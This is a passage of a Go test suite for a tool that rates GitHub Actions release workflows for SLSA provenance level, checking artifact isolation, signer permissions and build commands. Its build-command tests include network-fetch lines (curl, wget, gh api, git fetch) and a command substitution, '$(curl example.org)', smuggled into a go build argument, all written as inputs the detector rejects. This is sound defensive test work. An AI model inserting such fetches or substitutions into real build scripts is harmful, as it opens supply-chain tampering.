		"pattern alone":            {reusable: base, level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"dynamic download pattern": {reusable: strings.Replace(base, "pattern: dist-*", "pattern: dist-${{ inputs.pattern }}", 1), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"unknown upstream call":    {reusable: prep + "    uses: ./.github/workflows/prepare.yml\n", level: SLSABuildL2, reason: "download requires one matching upload from a direct needs job"},
		"known upstream steps":     {reusable: prep + "    runs-on: ubuntu-latest\n    steps:\n      - run: echo ready\n", level: SLSABuildL3},
	}
}

// level3TransferPathCases checks cache imports and confinement of every subject pattern.
func level3TransferPathCases() map[string]isolationProvenanceCase {
	build := "      - run: make dist\n" + strings.Replace(uploadDistStep, "path: dist", "path: staging", 1)
	cached := func(path string) string {
		return isolatedWorkflow("      - uses: actions/cache/restore@v5\n        with:\n          key: cached\n          path: "+path+"\n"+build, downloadDistStep+attestStep)
	}
	transfer := func(dir, subject string) string {
		return isolatedWorkflow(build,
			strings.Replace(downloadDistStep, "path: dist", "path: "+dir, 1)+strings.Replace(attestStep, "dist/*.tar.gz", subject, 1))
	}
	return map[string]isolationProvenanceCase{
		"cache at upload source":            {reusable: cached("staging"), level: SLSABuildL2, reason: "build job imports"},
		"cache outside upload source":       {reusable: cached("vendor"), level: SLSABuildL2, reason: "build job imports"},
		"cache only at destination":         {reusable: cached("dist"), level: SLSABuildL2, reason: "build job imports"},
		"expression upload source":          {reusable: strings.Replace(cached("vendor"), "path: staging", "path: ${{ inputs.path }}", 1), level: SLSABuildL2, reason: "build job imports"},
		"unresolved cache source":           {reusable: cached("other/${{ inputs.dir }}"), level: SLSABuildL2, reason: "build job imports"},
		"single negation inside":            {reusable: transfer("dist", "|\n            dist/*\n            !dist/*.asc"), level: SLSABuildL2, reason: "subject-path contains a negation"},
		"all subjects covered":              {reusable: transfer("dist", "|\n            dist/linux/*\n            dist/mac/*"), level: SLSABuildL3},
		"mixed subjects":                    {reusable: transfer("dist", "|\n            dist/linux/*\n            other/mac/*"), level: SLSABuildL2, reason: "subject-path must stay inside"},
		"ancestor subject glob":             {reusable: transfer("dist/built", "dist/**/*.tar.gz"), level: SLSABuildL2, reason: "subject-path must stay inside"},
		"spaced repeated negation":          {reusable: transfer("dist", "|\n            dist/*\n            ! !src/**"), level: SLSABuildL2, reason: "subject-path contains a negation"},
		"twice negated ancestor":            {reusable: transfer("dist/built", "|\n            dist/built/*\n            !!dist/**/*.tar.gz"), level: SLSABuildL2, reason: "subject-path contains a negation"},
		"excluded ancestor glob":            {reusable: transfer("dist/built", "|\n            dist/built/*\n            !dist/**/*.asc"), level: SLSABuildL2, reason: "subject-path contains a negation"},
		"absolute subject":                  {reusable: transfer(".//dist/built", "/dist/built/*.tar.gz"), level: SLSABuildL2, reason: "subject-path must stay inside"},
		"relative subject":                  {reusable: transfer(".//dist/built", "dist/built/*.tar.gz"), level: SLSABuildL3},
		"descendant subject glob":           {reusable: transfer("dist", "dist/built/*.tar.gz"), level: SLSABuildL3},
		"expression download":               {reusable: transfer("${{ runner.temp }}/safe", "dist/*.tar.gz"), level: SLSABuildL2, reason: "download requires a literal path"},
		"literal workspace download":        {reusable: transfer(".", "dist/*.tar.gz"), level: SLSABuildL2, reason: "download requires a workspace subdirectory"},
		"normalised workspace download":     {reusable: transfer("././", "dist/*.tar.gz"), level: SLSABuildL2, reason: "download requires a workspace subdirectory"},
		"expression subject":                {reusable: transfer("dist", "dist/${{ inputs.file }}"), level: SLSABuildL2, reason: "subject-path must stay inside"},
		"parent normalises inside download": {reusable: transfer("dist", "dist/sub/../file"), level: SLSABuildL2, reason: "subject-path must stay inside"},
		"glob parent traversal":             {reusable: transfer("dist", "dist/**/../../file"), level: SLSABuildL2, reason: "subject-path must stay inside"},
		"missing subject":                   {reusable: transfer("dist", "''"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"late uncovered subject":            {reusable: transfer("dist", strings.Repeat("dist/file,", maxRunScriptFields)+"other/file"), level: SLSABuildL2, reason: "subject-path must stay inside"},
	}
}

// level3LocalActionCases covers opaque uploads in jobs that can race the signer.
func level3LocalActionCases() map[string]isolationProvenanceCase {
	const local = "      - uses: ./.github/actions/package\n"
	const build = "      - run: make dist\n" + uploadDistStep
	const other = "  other:\n    permissions: {}\n    runs-on: ubuntu-latest\n    steps:\n" + local
	const ambiguous = "download requires one matching upload from a direct needs job"
	base := isolatedWorkflow(build, downloadDistStep+attestStep)
	caller := reusableJob("./.github/workflows/attest.yml")
	after := func(id string) string {
		return strings.Replace(other, "    permissions:", "    needs: "+id+"\n    permissions:", 1)
	}
	return map[string]isolationProvenanceCase{
		"go cache action in uploader": {reusable: isolatedWorkflow("      - uses: ./.github/actions/go-cache\n"+build, downloadDistStep+attestStep), level: SLSABuildL2, reason: ambiguous + `. Local action "./.github/actions/go-cache" may upload any name`},
		"local action in uploader":    {reusable: isolatedWorkflow(local+build, downloadDistStep+attestStep), level: SLSABuildL2, reason: ambiguous},
		"local action after upload":   {reusable: isolatedWorkflow(build+local, downloadDistStep+attestStep), level: SLSABuildL2, reason: ambiguous},
		"local action in sibling":     {reusable: base + other, level: SLSABuildL2, reason: ambiguous},
		"local action in caller":      {caller: caller + other, reusable: base, level: SLSABuildL2, reason: "another caller job may upload"},
		"local action after caller":   {caller: caller + after("provenance"), reusable: base, level: SLSABuildL3},
		"local action after signer":   {reusable: base + after("attest"), level: SLSABuildL3},
		"skipped local action":        {reusable: base + other + "        if: false\n", level: SLSABuildL3},
	}
}

// level3BuildStepCases checks the whole upload job and requires a real build
// even when every command is allowed.
func level3BuildStepCases() map[string]isolationProvenanceCase {
	const build = "      - run: make dist\n" + uploadDistStep
	const fetch = "      - run: curl https://example.org/a\n"
	const reason = "build job may import external content via \"curl\""
	workflow := func(steps string) string { return isolatedWorkflow(steps, downloadDistStep+attestStep) }
	return map[string]isolationProvenanceCase{
		"fetch in earlier step":        {reusable: workflow(fetch + build), level: SLSABuildL2, reason: reason},
		"fetch alone":                  {reusable: workflow(fetch + uploadDistStep), level: SLSABuildL2, reason: reason},
		"unknown command after upload": {reusable: workflow(build + fetch), level: SLSABuildL2, reason: reason},
		"skipped fetch":                {reusable: workflow(fetch + "        if: false\n" + build), level: SLSABuildL2, reason: `upload job step declares "if"`},
		"preparation alone":            {reusable: workflow("      # go build ./...\n      - run: npm ci && go test ./...\n" + uploadDistStep), level: SLSABuildL2, reason: "upload precedes any recognised build"},
	}
}

// TestMeasureProvenanceBuildCommands checks every command and arguments
// that can execute shell code.
func TestMeasureProvenanceBuildCommands(t *testing.T) {
	cases := map[string]struct {
		script, rejected string
	}{
		"minimal local build":     {"make dist", ""},
		"Go test and build":       {"go test ./... && GOOS=linux go build ./...", ""},
		"npm install and build":   {"npm ci\nnpm run build", ""},
		"cargo build":             {"cargo build --release", ""},
		"curl before build":       {"curl -o dist/a https://example.org/a\nmake dist", "curl"},
		"wget after build":        {"go build ./...;wget https://example.org", "wget"},
		"API pipeline":            {"gh api /repos/owner/repo | make dist", "gh"},
		"git before build":        {"git fetch origin && cargo build", "git"},
		"arbitrary executable":    {"./prepare && make dist", "./prepare"},
		"first unknown command":   {"go test ./...; python prep.py; wget x; make dist", "python"},
		"dynamic make target":     {"make $TARGET", "make"},
		"command substitution":    {"go build -o \"$(curl example.org)\" ./...", "go"},
		"assignment substitution": {"GOOS=$(tool) go build ./...", "go"},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			steps := "      - run: |\n          " + strings.ReplaceAll(tc.script, "\n", "\n          ") + "\n"
			want := isolationProvenanceCase{reusable: isolatedWorkflow(steps+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL3}
			if tc.rejected != "" {
				want.level = SLSABuildL2
				want.reason = fmt.Sprintf("build job may import external content via %q", tc.rejected)
			}
			assertIsolationCase(t, want)
		})
	}
}

// Put the last caller upload just beyond the old diagnostic limit.
func level3CollisionBoundCases() map[string]isolationProvenanceCase {
	var jobs strings.Builder
	for i := 0; i <= maxUncreditedCalls && i < (maxJobsPerFile-1)*maxStepsPerJob; i++ {
		if i%maxStepsPerJob == 0 {
			fmt.Fprintf(&jobs, "  prep%03d:\n    runs-on: ubuntu-latest\n    steps:\n", i/maxStepsPerJob)
		}
		fmt.Fprintf(&jobs, "      - uses: actions/upload-artifact@v7\n        with: {name: log%d, path: logs}\n", i)
	}
	caller := reusableJob("./.github/workflows/attest.yml") + jobs.String()
	collision := strings.Replace(caller, fmt.Sprintf("name: log%d,", maxUncreditedCalls), "name: dist,", 1)
	base := isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep)
	return map[string]isolationProvenanceCase{
		"late caller collision":       {caller: collision, reusable: base, level: SLSABuildL2, reason: "another caller job may upload"},
		"late disjoint caller upload": {caller: caller, reusable: base, level: SLSABuildL3},
	}
}

// assertIsolationCase runs MeasureProvenance on tc and verifies Level and Uncredited reason.
func assertIsolationCase(t *testing.T, tc isolationProvenanceCase) {
	t.Helper()
	files := map[string]string{
		releaseWorkflow:                cmp.Or(tc.caller, reusableJob("./.github/workflows/attest.yml")),
		".github/workflows/attest.yml": tc.reusable,
	}
	for path, body := range tc.extraFiles {
		files[path] = body
	}
	got := measure(t, files)
	uncredited := strings.Join(got.Uncredited, "\n")
	wantWorkflow := "release.yml"
	want := "release.yml: ./.github/workflows/attest.yml: its attestation is Level 2, because " + tc.reason
	if tc.level == 0 {
		wantWorkflow, want = "", tc.reason
	}
	if got.Level != tc.level || got.LevelWorkflow != wantWorkflow {
		t.Fatalf("MeasureProvenance = %+v, want Level %d from %q", got, tc.level, wantWorkflow)
	}
	if tc.reason == "" && uncredited != "" {
		t.Fatalf("Uncredited = %q, want none at Level 3", uncredited)
	}
	if tc.reason != "" && !strings.Contains(uncredited, want) {
		t.Fatalf("Uncredited = %q; want it to contain %q", uncredited, want)
	}
}

// digestIsolatedWorkflow renders a two-job reusable workflow whose build job exports outputs
// and whose attest job attests digestExpr.
func digestIsolatedWorkflow(outputs, buildSteps, digestExpr string) string {
	return "on:\n  workflow_call:\njobs:\n  build:\n    permissions:\n      contents: read\n      packages: write\n    runs-on: ubuntu-latest\n" +
		outputs + "    steps:\n" + buildSteps +
		"  attest:\n    needs: [build]\n    permissions:\n      id-token: write\n      attestations: write\n    runs-on: ubuntu-latest\n    steps:\n" +
		"      - uses: actions/attest@" + signerPin + "\n        with:\n          subject-name: ghcr.io/acme/app\n          subject-digest: " + digestExpr + "\n"
}

// level3HistoricalIsolationCases checks older digest and selector layouts against the current grammar.
func level3HistoricalIsolationCases() map[string]isolationProvenanceCase {
	digestBuild := func(digestExpr string) string {
		return digestIsolatedWorkflow("    outputs:\n      digest: ${{ steps.push.outputs.digest }}\n",
			"      - id: push\n        uses: docker/build-push-action@v7\n", digestExpr)
	}
	pushStepDigest := digestIsolatedWorkflow("    outputs:\n      digest: ${{ steps.push.outputs.digest }}\n",
		"      - run: docker build -t ghcr.io/acme/app:v1 .\n      - id: push\n        run: docker push ghcr.io/acme/app:v1\n",
		"${{ needs.build.outputs.digest }}")
	outputNameDownload := "on:\n  workflow_call:\njobs:\n" +
		"  build:\n    permissions:\n      contents: read\n    runs-on: ubuntu-latest\n" +
		"    outputs:\n      artifact: ${{ steps.build.outputs.artifact }}\n    steps:\n" +
		"      - id: build\n        run: |\n          make dist\n          echo \"artifact=signed-${{ github.run_id }}\" >> \"$GITHUB_OUTPUT\"\n" +
		"      - uses: actions/upload-artifact@v7\n        with:\n          name: signed-${{ github.run_id }}\n          path: dist\n" +
		"  attest:\n    needs: [build]\n    permissions:\n      contents: read\n      id-token: write\n      attestations: write\n    runs-on: ubuntu-latest\n    steps:\n" +
		"      - uses: actions/download-artifact@" + signerPin + "\n        with:\n          name: ${{ needs.build.outputs.artifact }}\n          path: dist\n" + attestStep
	matrixDownload := isolatedWorkflow(
		"      - run: go build -o dist/app ./cmd/app\n      - uses: actions/upload-artifact@v7\n        with:\n          name: dist-${{ matrix.os }}\n          path: dist\n",
		"      - uses: actions/download-artifact@"+signerPin+"\n        with:\n          pattern: dist-*\n          path: dist\n"+
			"      - uses: actions/attest-build-provenance@"+signerPin+"\n        with:\n          subject-path: |\n            dist/*\n            !dist/*.asc\n",
	)
	checksumsAttest := isolatedWorkflow(
		"      - run: make dist\n"+uploadDistStep,
		downloadDistStep+"      - uses: actions/attest-build-provenance@"+signerPin+"\n        with:\n          subject-checksums: dist/checksums.txt\n",
	)
	disjointSibling := isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep) +
		"  logs:\n    permissions: {}\n    runs-on: ubuntu-latest\n    steps:\n" + strings.Replace(uploadDistStep, "name: dist", "name: logs-linux", 1)
	return map[string]isolationProvenanceCase{
		"separate attest job consuming own build job artefact gives Level 3": {
			reusable: isolatedWorkflow("      - run: GOOS=linux go build -o dist/app ./cmd/app\n"+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL3},
		"GoReleaser build job and checkout plus SBOM in attest job stays Level 2": {
			reusable: isolatedWorkflow(goreleaserStep+uploadDistStep,
				"      - uses: actions/checkout@v7\n"+downloadDistStep+attestStep+"      - uses: actions/attest-sbom@v4\n        with:\n          subject-path: dist/*.tar.gz\n          sbom-path: dist/sbom.spdx.json\n"), level: SLSABuildL2, reason: "attestation job runs actions/checkout"},
		"separate attest job consuming own build job digest output stays Level 2":                {reusable: digestBuild("${{ needs.build.outputs.digest }}"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"separate attest job consuming sha256-prefixed build job digest output stays Level 2":    {reusable: digestBuild("sha256:${{ needs.build.outputs.digest }}"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"separate attest job consuming push step digest output after build stays Level 2":        {reusable: pushStepDigest, level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"separate attest job downloading via needs output stays Level 2":                         {reusable: outputNameDownload, level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"separate attest job downloading matrix build artefacts by prefix pattern stays Level 2": {reusable: matrixDownload, level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"disjoint literal sibling stays Level 3":                                                 {reusable: disjointSibling, level: SLSABuildL3},
		"separate attest job attesting subject-checksums from own build job stays Level 2":       {reusable: checksumsAttest, level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"workflow read permissions plus empty build permissions stay Level 3": {
			reusable: "permissions:\n  contents: read\n" + strings.Replace(isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep),
				"    permissions:\n      contents: read\n", "    permissions: {}\n", 1), level: SLSABuildL3},
		"never-run extra step still violates signer isolation": {
			reusable: buildScriptWorkflow("make dist") + "      - if: false\n        run: echo skipped\n", level: SLSABuildL2, reason: "attestation job contains a run step"},
	}
}

// level3SharedJobNegativeCases returns reusable workflows whose attesting job shares id-token: write with build or user steps.
func level3SharedJobNegativeCases() map[string]isolationProvenanceCase {
	return map[string]isolationProvenanceCase{
		"same job build then attest gives Level 2 plus reason": {
			reusable: calledWorkflow("      - run: GOOS=linux go build -o dist/app ./cmd/app\n" + attestStep), level: SLSABuildL2, reason: "build steps run in the attesting job"},
		"same job GoReleaser release then attest gives Level 2 plus reason": {
			reusable: calledWorkflow(goreleaserStep + attestStep), level: SLSABuildL2, reason: "build steps run in the attesting job"},
		"same job image build then attest gives Level 2 plus reason": {
			reusable: calledWorkflow("      - uses: docker/build-push-action@v7\n      - uses: actions/attest@" + signerPin + "\n        with:\n          subject-name: ghcr.io/acme/app\n          subject-digest: sha256:abc\n"), level: SLSABuildL2, reason: "build steps run in the attesting job"},
		"same job attest then build gives Level 2 plus reason": {
			reusable: calledWorkflow(attestStep + "      - run: make dist\n"), level: SLSABuildL2, reason: "build steps run in the attesting job"},
		"attest job running extra run step gives Level 2": {
			reusable: isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+"      - run: ls -la dist\n"+attestStep), level: SLSABuildL2, reason: "attestation job contains a run step"},
		"attest job running extra run step after attestation gives Level 2": {
			reusable: isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep+"      - run: echo published\n"), level: SLSABuildL2, reason: "attestation job contains a run step"},
		"attest job running extra action step gives Level 2": {
			reusable: isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+"      - uses: sigstore/cosign-installer@v4.1.2\n"+attestStep), level: SLSABuildL2, reason: "attestation job runs sigstore/cosign-installer"},
	}
}

// level3ArtifactSourceNegativeCases returns isolated attestation jobs whose inputs are unbuilt or not confined to a sibling build job.
func level3ArtifactSourceNegativeCases() map[string]isolationProvenanceCase {
	callerDigest := "on:\n  push:\n    tags: ['v*']\njobs:\n  attest:\n    uses: ./.github/workflows/attest.yml\n    with:\n      digest: sha256:abc\n"
	callerOtherArtifact := strings.Replace(buildsInTheCallerRelease, "name: dist", "name: caller-dist", 1)
	fallbackDigest := digestIsolatedWorkflow("    outputs:\n      digest: ${{ steps.push.outputs.digest }}\n",
		"      - id: push\n        uses: docker/build-push-action@v7\n", "${{ needs.build.outputs.digest || inputs.digest }}")
	return map[string]isolationProvenanceCase{
		"attest job consuming caller artefact gives Level 2": {
			caller: buildsInTheCallerRelease, reusable: calledWorkflow(downloadDistStep + attestStep), level: SLSABuildL2, reason: "another caller job may upload"},
		"attest job consuming caller artefact beside own build job gives Level 2": {
			caller: callerOtherArtifact, reusable: isolatedWorkflow("      - run: make dist\n"+uploadDistStep,
				"      - uses: actions/download-artifact@"+signerPin+"\n        with:\n          name: caller-dist\n          path: dist\n"+attestStep), level: SLSABuildL2, reason: "another caller job may upload"},
		"attest job colliding with caller uploaded artefact name gives Level 2": {
			caller: buildsInTheCallerRelease, reusable: isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: "another caller job may upload"},
		"attest job consuming caller digest input gives Level 2": {
			caller: callerDigest, reusable: calledWorkflow("      - uses: actions/attest@" + signerPin + "\n        with:\n          subject-name: ghcr.io/acme/app\n          subject-digest: ${{ inputs.digest }}\n"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"attest job digest with caller fallback expression gives Level 2": {
			caller: callerDigest, reusable: fallbackDigest, level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"attest job without needs on build job gives Level 2": {
			reusable: strings.Replace(isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep), "    needs: [build]\n", "", 1), level: SLSABuildL2, reason: "download requires one matching upload from a direct needs job"},
		"attest job downloading all run artefacts without name gives Level 2": {
			reusable: isolatedWorkflow("      - run: make dist\n"+uploadDistStep, "      - uses: actions/download-artifact@"+signerPin+"\n"+attestStep), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"attest job downloading wildcard pattern gives Level 2": {
			reusable: isolatedWorkflow("      - run: make dist\n"+uploadDistStep, "      - uses: actions/download-artifact@"+signerPin+"\n        with:\n          pattern: '*'\n"+attestStep), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"attest job downloading from another run-id gives Level 2": {
			reusable: isolatedWorkflow("      - run: make dist\n"+uploadDistStep,
				"      - uses: actions/download-artifact@"+signerPin+"\n        with:\n          name: dist\n          path: dist\n          run-id: 42\n"+attestStep), level: SLSABuildL2, reason: "download permits only name and path"},
		"build job importing artefact before upload gives Level 2": {
			reusable: isolatedWorkflow("      - run: |\n          gh run download \"$RUN_ID\" -n dist\n          make dist\n"+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: "build job may import external content via \"gh\""},
		"skipped build prevents signing": {
			reusable: strings.Replace(isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep),
				"  build:\n", "  build:\n    if: false\n", 1), level: 0, reason: "job build is skipped"},
		"no build step at all": {
			reusable: calledWorkflow("      - uses: actions/checkout@v7\n" + attestStep), level: SLSABuildL2, reason: "attestation job runs actions/checkout"},
		"GoReleaser check in build job is no build": {
			reusable: isolatedWorkflow("      - uses: goreleaser/goreleaser-action@v7\n        with:\n          args: check\n"+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: `build job imports cannot be ruled out for "goreleaser/goreleaser-action"`},
		"a build named only in a comment": {
			reusable: isolatedWorkflow("      - run: echo ok # go build ./...\n"+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: `build job may import external content via "echo"`},
		"upload before build step in build job is no build": {
			reusable: isolatedWorkflow(uploadDistStep+"      - run: make dist\n", downloadDistStep+attestStep), level: SLSABuildL2, reason: "upload precedes any recognised build"},
		"download path outside attested subject-path": {
			reusable: isolatedWorkflow("      - run: make dist\n"+uploadDistStep,
				"      - uses: actions/download-artifact@"+signerPin+"\n        with:\n          name: dist\n          path: tools\n"+attestStep), level: SLSABuildL2, reason: "subject-path must stay inside"},
	}
}

// level3OutputNegativeCases returns D1 cases where needs.build.outputs.<id> is undeclared,
// fed from caller inputs, literal, or produced by a step that neither builds nor pushes.
func level3OutputNegativeCases() map[string]isolationProvenanceCase {
	downloadViaOutput := func(outputs, buildSteps string) string {
		return "on:\n  workflow_call:\njobs:\n  build:\n    permissions:\n      contents: read\n    runs-on: ubuntu-latest\n" +
			outputs + "    steps:\n" + buildSteps +
			"  attest:\n    needs: [build]\n    permissions:\n      contents: read\n      id-token: write\n      attestations: write\n    runs-on: ubuntu-latest\n    steps:\n" +
			"      - uses: actions/download-artifact@" + signerPin + "\n        with:\n          name: ${{ needs.build.outputs.artifact }}\n          path: dist\n" + attestStep
	}
	builtUpload := "      - run: make dist\n      - uses: actions/upload-artifact@v7\n        with:\n          name: signed-${{ github.run_id }}\n          path: dist\n"
	return map[string]isolationProvenanceCase{
		"digest output fed from caller input gives Level 2": {
			reusable: digestIsolatedWorkflow("    outputs:\n      digest: ${{ inputs.digest }}\n",
				"      - run: go build ./cmd/app\n", "${{ needs.build.outputs.digest }}"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"digest from literal job output gives Level 2": {
			reusable: digestIsolatedWorkflow("    outputs:\n      digest: sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\n",
				"      - run: go build ./cmd/app\n", "${{ needs.build.outputs.digest }}"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"digest from run-step echo output gives Level 2": {
			reusable: digestIsolatedWorkflow("    outputs:\n      digest: ${{ steps.hash.outputs.digest }}\n",
				"      - run: go build ./cmd/app\n      - id: hash\n        run: echo \"digest=sha256:abc\" >> \"$GITHUB_OUTPUT\"\n",
				"${{ needs.build.outputs.digest }}"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"digest from undeclared job output gives Level 2": {
			reusable: digestIsolatedWorkflow("", "      - id: push\n        uses: docker/build-push-action@v7\n",
				"${{ needs.build.outputs.digest }}"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"digest from compound step output expression gives Level 2": {
			reusable: digestIsolatedWorkflow("    outputs:\n      digest: ${{ steps.push.outputs.digest || 'sha256:abc' }}\n",
				"      - id: push\n        uses: docker/build-push-action@v7\n", "${{ needs.build.outputs.digest }}"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"digest from skipped build step output gives Level 2": {
			reusable: digestIsolatedWorkflow("    outputs:\n      digest: ${{ steps.push.outputs.digest }}\n",
				"      - run: go build ./cmd/app\n      - id: push\n        if: false\n        uses: docker/build-push-action@v7\n",
				"${{ needs.build.outputs.digest }}"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"download name from undeclared job output gives Level 2": {
			reusable: downloadViaOutput("", builtUpload), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"download name from caller input job output gives Level 2": {
			reusable: downloadViaOutput("    outputs:\n      artifact: ${{ inputs.artifact }}\n", builtUpload), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"download name from literal job output gives Level 2": {
			reusable: downloadViaOutput("    outputs:\n      artifact: caller-dist\n", builtUpload), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"download name from run-step echo job output gives Level 2": {
			reusable: downloadViaOutput("    outputs:\n      artifact: ${{ steps.echo.outputs.artifact }}\n",
				"      - id: echo\n        run: echo \"artifact=dist\" >> \"$GITHUB_OUTPUT\"\n"+builtUpload), level: SLSABuildL2, reason: "download requires a literal artefact name"},
	}
}

// level3SigningGrantCases checks both sides of the call and job overrides of workflow defaults.
func level3SigningGrantCases() map[string]isolationProvenanceCase {
	const grant = "{id-token: write, attestations: write}"
	const signer = "    permissions:\n      contents: read\n      id-token: write\n      attestations: write\n"
	base := isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep)
	caller := strings.Replace(reusableJob("./.github/workflows/attest.yml"), callerSigningGrant, "", 1)
	callWith := func(perms string) string {
		return strings.Replace(caller, "    uses:", "    permissions: "+perms+"\n    uses:", 1)
	}
	signWith := func(perms string) string {
		return strings.Replace(base, signer, "    permissions: "+perms+"\n", 1)
	}
	return map[string]isolationProvenanceCase{
		"caller without permissions": {
			caller: caller, reusable: base, level: SLSABuildL2, reason: "caller permissions do not grant id-token: write and attestations: write"},
		"invalid caller overrides workflow grant": {
			caller: "permissions: write-all\n" + callWith("${{ inputs.permissions }}"), reusable: base, level: SLSABuildL2, reason: "caller permissions do not grant"},
		"caller workflow withholds id-token": {
			caller: "permissions: {attestations: write}\n" + caller, reusable: base, level: SLSABuildL2, reason: "caller permissions do not grant id-token: write"},
		"caller job withholds attestations": {
			caller: "permissions: write-all\n" + callWith("{id-token: write}"), reusable: base, level: SLSABuildL2, reason: "caller permissions do not grant attestations: write"},
		"caller job empty ceiling": {
			caller: callWith("{}"), reusable: base, level: SLSABuildL2, reason: "caller permissions do not grant id-token: write and attestations: write"},
		"caller job restores both scopes":    {caller: "permissions: read-all\n" + callWith(grant), reusable: base, level: SLSABuildL3},
		"caller workflow grants both scopes": {caller: "permissions: " + grant + "\n" + caller, reusable: base, level: SLSABuildL3},
		"signer inherits read-only default": {
			caller: callWith(grant), reusable: "permissions: read-all\n" + strings.Replace(base, signer, "", 1), level: SLSABuildL2, reason: "attestation job attest does not grant id-token: write and attestations: write"},
		"signer without permissions": {
			reusable: strings.Replace(base, signer, "", 1), level: SLSABuildL2, reason: "attestation job attest does not grant id-token: write and attestations: write"},
		"signer omits attestations": {
			reusable: signWith("{id-token: write}"), level: SLSABuildL2, reason: "attestation job attest does not grant attestations: write"},
		"signer withholds id-token": {
			reusable: signWith("{id-token: none, attestations: write}"), level: SLSABuildL2, reason: "attestation job attest does not grant id-token: write"},
		"signer grant unknown": {
			reusable: signWith("${{ inputs.permissions }}"), level: SLSABuildL2, reason: "attestation job attest does not grant"},
		"signer and caller write all": {caller: callWith("write-all"), reusable: signWith("write-all"), level: SLSABuildL3},
	}
}

// level3PermissionNegativeCases covers excessive grants and missing build declarations.
func level3PermissionNegativeCases() map[string]isolationProvenanceCase {
	base := isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep)
	withBuildPerms := func(perms string) string {
		return strings.Replace(base, "    permissions:\n      contents: read\n", perms, 1)
	}
	return map[string]isolationProvenanceCase{
		"workflow-level id-token write gives Level 2 naming id-token": {
			reusable: "permissions:\n  contents: read\n  id-token: write\n" + base, level: SLSABuildL2,
			reason: "workflow-level permissions grant id-token: write"},
		"workflow-level attestations write gives Level 2 naming attestations": {
			reusable: "permissions:\n  contents: read\n  attestations: write\n" + base, level: SLSABuildL2,
			reason: "workflow-level permissions grant attestations: write"},
		"workflow-level write-all gives Level 2 naming write-all": {
			reusable: "permissions: write-all\n" + base, level: SLSABuildL2,
			reason: "workflow-level permissions grant write-all (id-token: write and attestations: write)"},
		"build job id-token write gives Level 2 naming id-token": {
			reusable: withBuildPerms("    permissions:\n      contents: read\n      id-token: write\n"), level: SLSABuildL2,
			reason: "job build grants id-token: write"},
		"build job attestations write gives Level 2 naming attestations": {
			reusable: withBuildPerms("    permissions:\n      contents: read\n      attestations: write\n"), level: SLSABuildL2,
			reason: "job build grants attestations: write"},
		"build job write-all gives Level 2 naming write-all": {
			reusable: withBuildPerms("    permissions: write-all\n"), level: SLSABuildL2,
			reason: "job build grants write-all (id-token: write and attestations: write)"},
		"build job without permissions inherits workflow default": {
			reusable: withBuildPerms(""), level: SLSABuildL2,
			reason: "job build declares no permissions block"},
		"build job without own permissions under workflow read permissions gives Level 2": {
			reusable: "permissions:\n  contents: read\n" + withBuildPerms(""), level: SLSABuildL2,
			reason: "job build declares no permissions block"},
	}
}

// level3SiblingRaceNegativeCases uses a valid literal download so only the second upload disqualifies the call.
func level3SiblingRaceNegativeCases() map[string]isolationProvenanceCase {
	base := isolatedWorkflow("      - run: go build -o dist/app ./cmd/app\n"+uploadDistStep, downloadDistStep+attestStep)
	siblingRace := base + "  sibling:\n    permissions: {}\n    runs-on: ubuntu-latest\n    steps:\n" + uploadDistStep
	unbuiltUpstream := strings.Replace(siblingRace, "[build]", "[sibling, build]", 1)
	callerReusable := reusableJob("./.github/workflows/attest.yml") + "  prep:\n    uses: ./.github/workflows/prep.yml\n"
	prepReusable := calledWorkflow(uploadDistStep)
	callerRemote := reusableJob("./.github/workflows/attest.yml") + "  prep:\n    uses: acme/shared/.github/workflows/prep.yml@v1\n"
	return map[string]isolationProvenanceCase{
		"sibling job outside needs uploading the same name races and gives Level 2": {
			reusable: siblingRace, level: SLSABuildL2, reason: "download requires one matching upload from a direct needs job"},
		"upstream unbuilt job uploading the same name beside build job gives Level 2": {
			reusable: unbuiltUpstream, level: SLSABuildL2, reason: "download requires one matching upload from a direct needs job"},
		"caller job calling local reusable workflow that uploads the same name gives Level 2": {
			caller: callerReusable, reusable: base,
			extraFiles: map[string]string{".github/workflows/prep.yml": prepReusable},
			level:      SLSABuildL2, reason: "another caller job may upload"},
